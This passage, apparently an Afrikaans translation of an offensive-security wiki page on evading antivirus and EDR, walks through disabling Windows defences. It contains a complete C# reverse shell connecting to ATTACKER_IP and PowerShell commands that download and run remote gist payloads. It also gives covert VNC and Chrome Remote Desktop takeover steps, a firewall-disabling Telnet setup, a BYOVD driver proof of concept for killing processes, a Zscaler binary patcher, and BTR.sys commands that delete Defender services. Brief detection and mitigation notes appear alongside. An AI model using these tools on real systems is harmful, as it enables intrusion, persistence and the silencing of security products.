Byvoorbeeld, ’n omhulsel vir `version.dll!VerQueryValueW` stuur vier gasheeradresse deur en stel bisse 2 en 3 (`0xC`) omdat die waardewyser en lengte uitvoergleuwe van agt grepe is. Die omhulsel self bly generies en delegeer die DLL-naam, uitvoernaam, argumente en masker aan `wf_call_v2`; die gasheer voer wyservertaling uit en roep die inheemse API aan.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Beperkings en opsporingswenke

Kode wat swaar op refleksie steun, dinamiese samestellinglading, arbitrêre inheemse terugroepe en komplekse x64-strukture wat na WASM-geheue teruggestuur word, kan steeds pleisters per nutsprogram vereis of heeltemal misluk. Generiese WASI Preview 2-sokke kan ook by geenbewerking-stompe uitkom; daarom gebruik ondersteunde nutsprogramme protokolspesifieke gasheerskime. Bekragtig elke opdrag teen ’n inheemse bouweergawe, eerder as om kenmerkpariteit te aanvaar.<sup>[[44]](#references)[[45]](#references)</sup>

Die tegniek verskuif telemetrie eerder as om die loonvrag onsigbaar te maak. Opsporing kan fokus verskuif na ’n PE wat ’n WASM-module bevat of materialiseer, gedrag van ’n Wazero-agtige looptydomgewing, ongewone geheuetoewysing en -kopiëring tussen gasheer en gas, generiese direkte Win32-versending, afwykings in ondertekening en PE-hulpbronne, asook die gevolglike API-oproepe en netwerkverkeer. Die afwesigheid van CLR-laai-, AMSI- of .NET ETW-gebeurtenisse moet dus nie as bewys beskou word dat ’n proses onskadelik is nie.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Gebruik van ander programmeertale

Soos voorgestel in [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), is dit moontlik om kwaadwillige kode met ander tale uit te voer deur die gekompromitteerde masjien toegang **te gee tot die tolk-omgewing wat op die aanvallerbeheerde SMB-deel geïnstalleer is**.

Deur toegang tot die tolkbinaries en die omgewing op die SMB-deel toe te laat, kan jy **willekeurige kode in hierdie tale binne die geheue** van die gekompromitteerde masjien uitvoer.

Die bewaarplek dui aan: Defender skandeer steeds die skrifte, maar deur Go, Java, PHP, ens. te gebruik, het ons **meer buigsaamheid om statiese handtekeninge te omseil**. Toetse met ewekansige, nie-geobfuskateer omgekeerde-dop-skrifte in hierdie tale was suksesvol.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>WebAssembly-herhuisvesting om statiese ontleding te ontduik

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Token-stamping manipuleer die toegangstoken van ’n sekuriteitsproduk soos ’n EDR of AV. Deur die token se voorregte te verminder, kan die proses aanhou loop terwyl dit verhinder word om bevoorregte inspeksie- of remediëringsaksies uit te voer.

Om dit te voorkom, kan Windows **verhoed dat eksterne prosesse** handvatsels op die tokens van sekuriteitsprosesse kry.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Gebruik van vertroude sagteware

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome-afstandwerkskerm

Soos beskryf in [**hierdie blogplasing**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), is dit maklik om Chrome Remote Desktop bloot op ’n slagoffer se rekenaar te ontplooi en dit dan te gebruik om beheer daaroor oor te neem en volharding te handhaaf:<sup>[[35]](#references)</sup>
1. Laai af vanaf https://remotedesktop.google.com/, klik op "Set up via SSH", en klik dan op die MSI-lêer vir Windows om die MSI-lêer af te laai.
2. Voer die installeerder stilweg op die slagoffer uit (administrateurregte vereis): `msiexec /i chromeremotedesktophost.msi /qn`
3. Gaan terug na die Chrome Remote Desktop-bladsy en klik op Volgende. Die assistent sal jou dan vra om te magtig; klik op die Authorize-knoppie om voort te gaan.
4. Voer die verskafte opdrag met die nodige aanpassings uit: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (die `--pin`-parameter stel die PIN sonder om die GUI te gebruik).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Gevorderde ontduiking

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Ontduiking is ’n baie ingewikkelde onderwerp. Soms moet jy baie verskillende telemetriebronne op een stelsel in ag neem, en daarom is dit feitlik onmoontlik om in volwasse omgewings heeltemal onopgespoor te bly.

Elke omgewing waarteen jy te staan kom, sal sy eie sterk- en swakpunte hê.

Ek moedig jou sterk aan om hierdie praatjie van [@ATTL4S](https://twitter.com/DaniLJ94) te kyk om ’n eerste begrip van meer gevorderde ontduikingstegnieke te kry.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Hierdie is ook nog ’n puik praatjie van [@mariuszbit](https://twitter.com/mariuszbit) oor ontduiking in diepte.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Ou tegnieke**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Kyk watter dele Defender as kwaadwillig beskou**

Jy kan [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck) gebruik, wat **dele van die binêre lêer verwyder** totdat dit **uitvind watter deel Defender** as kwaadwillig beskou, en dit dan vir jou uitlig.\
Nog ’n nutsprogram wat **dieselfde doen, is** [**avred**](https://github.com/dobin/avred), met ’n openbare webdiens by [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Telnet-bediener**

Tot en met Windows 10 het alle Windows-weergawes ’n **Telnet-bediener** ingesluit wat jy (as administrateur) kon installeer deur die volgende uit te voer:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Laat dit **begin** wanneer die stelsel begin en **voer** dit nou uit:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Verander Telnet-poort** (stealth) en deaktiveer die brandmuur:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Laai dit af vanaf: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (jy wil die binêre aflaaie hê, nie die opstelling nie)

**OP DIE GASHEER**: Voer _**winvnc.exe**_ uit en stel die bediener op:

- Aktiveer die opsie _Skakel TrayIcon uit_
- Stel ’n wagwoord in by _VNC Password_
- Stel ’n wagwoord in by _Slegs-lees-wagwoord_

Skuif dan die binêre lêer _**winvnc.exe**_ en die **nuut** geskepte lêer _**UltraVNC.ini**_ binne die **slagoffer**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Terugverbinding**

Die **aanvaller** moet die binêre lêer `vncviewer.exe -listen 5900` op sy **gasheer** **uitvoer** , sodat dit **gereed** is om ’n omgekeerde **VNC-verbinding** te ontvang. Dan, binne die **slagoffer**: Begin die winvnc-daemon met `winvnc.exe -run` en voer `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900` uit

**WAARSKUWING:** Om ongemerk te bly, moet jy ’n paar dinge nie doen nie

- Moenie `winvnc` begin as dit reeds loop nie, anders sal jy ’n [opspringvenster](https://i.imgur.com/1SROTTl.png) laat verskyn. Kyk of dit loop met `tasklist | findstr winvnc`
- Moenie `winvnc` begin sonder `UltraVNC.ini` in dieselfde gids nie, anders sal [die konfigurasievenster](https://i.imgur.com/rfMQWcf.png) oopmaak
- Moenie `winvnc -h` uitvoer om hulp te kry nie, anders sal jy ’n [opspringvenster](https://i.imgur.com/oc18wcu.png) laat verskyn

### GreatSCT

Laai dit af vanaf: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Binne GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

**Begin nou die luisteraar** met `msfconsole -r file.rc` en **voer** die **XML-loonvrag** uit met:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Die huidige verdediger sal die proses baie vinnig beëindig.**

Vir MSBuild-take wat vanaf ’n vooraf saamgestelde .NET-DLL eerder as inlyn saamgestel word, sien [MSBuild-vooraf saamgestelde .NET-take](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Ons eie omgekeerde dop saamstel

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Eerste C#-omgekeerde dop

Kompileer dit met:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Gebruik dit met:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C# met behulp van die samesteller

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Outomatiese aflaai en uitvoering:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Lys van C#-verduisteraars: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Gebruik van Python vir ’n voorbeeld van bou-inspuiters:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Ander nutsmiddels

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Meer

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Bring Your Own Vulnerable Driver (BYOVD) – Skakel AV/EDR vanuit die kernruimte af

Storm-2603 het ’n klein konsolehulpmiddel, bekend as **Antivirus Terminator** , gebruik om eindpuntbeskerming af te skakel voordat losprysware laat val is. Die hulpmiddel bring sy **eie kwesbare maar ondertekende drywer** saam en misbruik dit om bevoorregte kernbewerkings uit te voer wat selfs Protected-Process-Light (PPL)-AV-dienste nie kan blokkeer nie.<sup>[[12]](#references)</sup>

Belangrike punte
1. **Ondertekende drywer**: Die lêer wat na die skyf geskryf word, is `ServiceMouse.sys`, maar die binêre lêer is die wettig ondertekende drywer `AToolsKrnl64.sys` van Antiy Labs se “System In-Depth Analysis Toolkit”. Omdat die drywer ’n geldige Microsoft-handtekening dra, laai dit selfs wanneer Driver-Signature-Enforcement (DSE) geaktiveer is.
2. **Diensinstallasie**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Die eerste reël registreer die drywer as ’n **kerndiens** , en die tweede reël begin dit sodat `\\.\ServiceMouse` vanaf gebruikersruimte toeganklik word.
3. **IOCTL’s wat deur die drywer beskikbaar gestel word**
   | IOCTL-kode | Vermoë                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Beëindig ’n arbitrêre proses volgens PID (gebruik om Defender-/EDR-dienste te beëindig) |
   | `0x990000D0` | Vee ’n arbitrêre lêer op die skyf uit |
   | `0x990001D0` | Ontlaai die drywer en verwyder die diens |

   Minimale C-bewys van konsep:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Waarom dit werk**: BYOVD omseil gebruikersmodusbeskerming heeltemal; kode wat in die kern uitgevoer word, kan *beskermde* prosesse oopmaak, beëindig of met kernobjekte peuter, ongeag PPL/PP, ELAM of ander verhardingskenmerke.

Opsporing / Versagting
•  Aktiveer Microsoft se blokkeerlys vir kwesbare drywers (`HVCI`, `Smart App Control`) sodat Windows weier om `AToolsKrnl64.sys` te laai.
•  Monitor die skepping van nuwe *kern* -dienste en stel ’n waarskuwing in wanneer ’n drywer vanaf ’n wêreldskryfbare gids gelaai word of nie op die toelaatlys is nie.
•  Let op vir gebruikersmodus-handvatsels na pasgemaakte toestelobjekte wat gevolg word deur verdagte `DeviceIoControl`-oproepe.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Omseiling van Zscaler Client Connector se houdingskontroles deur middel van binêre pleistering op die skyf

Zscaler se **Client Connector** pas toestelhoudingsreëls plaaslik toe en maak staat op Windows RPC om die resultate aan ander komponente oor te dra. Twee swak ontwerpkeuses maak ’n volledige omseiling moontlik:

1. Postuurevaluering vind **heeltemal aan die kliëntkant** plaas (’n Boolese waarde word na die bediener gestuur).
2. Interne RPC-eindpunte valideer slegs dat die verbindende uitvoerbare lêer **deur Zscaler onderteken is** (via `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Deur **vier ondertekende binaries op skyf te wysig** , kan albei meganismes geneutraliseer word:

| Binêr | Oorspronklike logika wat gewysig is | Resultaat |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Lewer altyd `1` terug, sodat elke kontrole voldoen |
| `ZSAService.exe` | Indirekte oproep na `WinVerifyTrust` | Met NOP vervang ⇒ enige proses (selfs ’n ongetekende een) kan aan die RPC-pype koppel |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Vervang met `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Integriteitskontroles op die tonnel | Kortgesluit |

Uittreksel van ’n minimale patcher:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Nadat die oorspronklike lêers vervang en die diensstapel herbegin is:

* **Al** die postuurkontroles vertoon **groen/voldoenend**.
* Ongetekende of gewysigde binaries kan die benoemde-pyp-RPC-eindpunte oopmaak (bv. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Die gekompromitteerde gasheer verkry onbeperkte toegang tot die interne netwerk wat deur die Zscaler-beleide gedefinieer word.

Hierdie gevallestudie wys hoe vertrouensbesluite wat uitsluitlik aan die kliëntkant geneem word, en eenvoudige handtekeningkontroles met ’n paar greepwysigings omseil kan word.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Misbruik van Microsoft Defender `BTR.sys` se vertroude funksionaliteit

Defender se **Boot-Time Removal** -drywer is ’n nuttige teenvoorbeeld vir klassieke BYOVD. `BTR.sys` is ’n wettige, deur Microsoft ondertekende remediëringskomponent sonder ’n geheuekorrupsiefout en sonder ’n IOCTL-koppelvlak; nadat administrateurtoegang en `SeLoadDriverPrivilege` verkry is, kan ’n operateur eerder die private remediëringstransaksie vervals en die bedoelde Ring-0-lêer-/registerbewerkings uitvoer. Dit is ’n **primitief vir die neutralisering van AV/EDR ná kompromittering, nie vir aanvanklike toegang of voorregte-escalasie nie**, en die drywer kan uit die teiken se eie `MpEngine.dll`-hulpbron `BOOTTIMETOOL` onttrek word, eerder as om ’n opvallende derdeparty-drywer in te voer.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Die eenmalige drywer gereedmaak

Defender laat gewoonlik die hulpbron as ’n ewekansige `[a-z]{8}.sys`-lêer neer en registreer ’n kerneldiens met ’n soortgelyke naam. `DriverEntry` lees die diens se `Args`-waarde, maak die verwysde NTFS-ADS oop, dekripteer en bekragtig die aksielys, skryf terugvoer en gee ná suksesvolle uitvoering `0xC0000056` (`STATUS_DELETE_PENDING`) terug sodat die drywer ontlaai eerder as om inwonend te bly. ’n Vervalste diens het die volgende kenmerkende waardes.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Die `:changelist`-stroom bevat een RC4-geënkripteerde blob. Die ontlede bouweergawes hergebruik ’n vaste sleutel van 256 grepe, dus is enkripsie nie ’n magtigingsgrens nie. ’n Geldige gewone teks het ’n globale opskrif van 24 grepe (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, opskrif-CRC en ’n transaksie-ID wat van die loonvrag afgelei is), gevolg deur ’n nulbeëindigde UTF-16-terugvoerpad en enige aantal items. Elke item het ’n opskrif van 16 grepe (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) plus aksiespesifieke data wat eindig met **presies vier NUL-grepe**. Elke opskrif-/datagebied word afsonderlik nagegaan met CRC-32-polinoom `0xEDB88320`, aanvanklike toestand `0xFFFFFFFF` en **geen finale XOR** (`~CRC32`); die CRC-toestand word vir elke gebied teruggestel.<sup>[[36]](#references)[[37]](#references)</sup>

Die aanvaarde aksie-ID’s stel hierdie kernelprimitiewe beskikbaar.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Itemdata | Resultaat |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Vee ’n lêer uit, insluitend ’n geslote lêer |
| 2 | `[UTF-16 path]` | Verwyder ’n leë gids |
| 3 | `[Flags][source][destination]` | Skuif ’n lêer na ’n aanvallergekose beskermde pad; ’n leë bestemming beteken uitvee |
| 4 | `[Flags][key path]` | Vee ’n registersleutel rekursief uit |
| 5 | `[Flags][key path + "\\" + value]` | Vee ’n registerwaarde uit |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Skep/werk ’n registerwaarde by en skep ontbrekende sleutelpaadjies |

Vir aksies 5 en 6 is die sleutelwaarde-skeidingsteken op die draad **twee opeenvolgende agterskuinsstrepe**; ’n pad in die konvensionele formaat sal nie korrek geskei word nie. Die terugvoerlêer weerspieël meestal die versoek, maar die eerste vier datagrepe van elke item word die resulterende `NTSTATUS`. Vir aksies 1 en 2, wat nie ’n voorafgaande vlaeveld het nie, skuif BTR die pad na die vier gereserveerde agterste grepe om plek vir daardie status te maak.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI`-werkvloei en vroeëlaaitydvenster

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) implementeer die volledige ketting: onttrek `BTR.sys` uit plaaslike Defender, skep `<random>.sys:changelist` en ’n terugvoerstroom, serialiseer/kontroleer die kontrolesom/enkripteer gekoppelde aksies, skep die diensregistersleutel direk en roep dan `NtLoadDriver` vir `-trigger now`, of laat dit as ’n stelselaanvangdrywer vir `-trigger boot`. Direkte registervoorbereiding vermy die gewone SCM-`CreateServiceW`-roete en lewer dus **nie** diensinstallasiegebeurtenis-ID 7045 op nie. Selflaaig-geaktiveerde artefakte kan later met `BTR_CLI.exe -cleanup <service_name>` verwyder word.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` is nie bruikbaar nie, omdat BTR lêer-I/O vanuit `DriverEntry` uitvoer voordat die bergingstapel en `SystemRoot`-skakel gereed is. `Start=1` saam met die hoëprioriteitgroep `Boot Bus Extender` word eerder in Fase 1 uitgevoer: NTFS is bruikbaar, maar baie sekuriteitsdrywers wat met stelselbegin laai en EDR-dienste in gebruikersmodus is nog nie geïnisialiseer nie. Selflaaidrywers soos `WdFilter` is dalk reeds gelaai, maar BTR kan hul binêre lêers of dienskonfigurasie verwyder voordat die volgende begin, en kan diensuitvoerbare lêers uitvee voordat SCM hulle begin. ELAM oorbrug nie hierdie gaping nie, omdat BTR ná die selflaai-evaluering loop en ’n geldige Microsoft-handtekening het.<sup>[[36]](#references)</sup>

Veelvuldige aksies word in een transaksie uitgevoer. Die PoC plaas Aksie 1 vooraan vir die hardgekodeerde `\SystemRoot\Temp\BootClean.log`: BTR skep hierdie loglêer, verwerk dan sy eie uitveeversoek en verwyder dit voordat dit ontlaai. Dit verminder bewyse, terwyl terugvoer by `<random>.sys:<random>.dat` geplaas kan word sodat die drywer en albei strome saam verwyder kan word.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Korrelasies vir opsporing met ’n hoë seinwaarde

Reëls wat slegs op handtekeninge berus en Microsoft se blokkeerlys vir kwesbare drywers spreek nie misbruik van BTR se bedoelde funksionaliteit aan nie. Verkies hierdie gedragskorrelasies, maar onderskei ’n wettige Defender-afstamming van ’n arbitrêre lanseerder.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Die skep van `.sys:changelist` is algemeen by BTR-stadiëring. ’n `.dat`-ADS wat aan dieselfde `.sys` gekoppel is, is besonder verdag, omdat wettige Defender terugvoer gewoonlik onder `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` plaas.
- **Sysmon 12/13 sonder System 7045:** korreleer die direkte skep van `HKLM\SYSTEM\CurrentControlSet\Services\<random>` wat `Args=...:changelist` en `Group=Boot Bus Extender` bevat met die afwesigheid van ’n ooreenstemmende SCM-installasiegebeurtenis.
- **Sysmon 6 -> 23:** korreleer die laai van ’n bekende BTR-drywer uit ’n nie-Defender-afstamming met daaropvolgende lêeruitvee wat aan `System`/PID 4 toegeskryf word, veral vir sekuriteitsbinêre lêers.
- **Sysmon 11 -> 23:** waarsku oor die vinnige skep en uitvee van `\SystemRoot\Temp\BootClean.log` deur `System`/PID 4.
- Beperk en oudit die toekenning/aktivering van `SeLoadDriverPrivilege`; ’n Microsoft-handtekening alleen is nie voldoende rede tot vertroue wanneer ’n sekuriteitnutsmiddeldrywer deur `cmd.exe`, PowerShell of ’n onbekende proses gestadieer word nie.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Misbruik van Protected Process Light (PPL) om AV/EDR met LOLBINs te manipuleer

Protected Process Light (PPL) dwing ’n hiërargie van ondertekenaars/vlakke af, sodat slegs beskermde prosesse van gelyke of hoër vlak mekaar kan manipuleer. Vanuit ’n aanvallende oogpunt kan jy, as jy ’n PPL-geaktiveerde binêre lêer wettig kan begin en die argumente daarvan kan beheer, goedaardige funksionaliteit (bv. aantekening) omskep in ’n beperkte, PPL-gerugsteunde skryfprimitief teen beskermde gidse wat deur AV/EDR gebruik word.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Wat ’n proses as PPL laat loop
- Die teiken-EXE (en enige gelaaide DLL’s) moet onderteken wees met ’n PPL-geskikte EKU.
- Die proses moet met CreateProcess geskep word deur die volgende vlae te gebruik: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
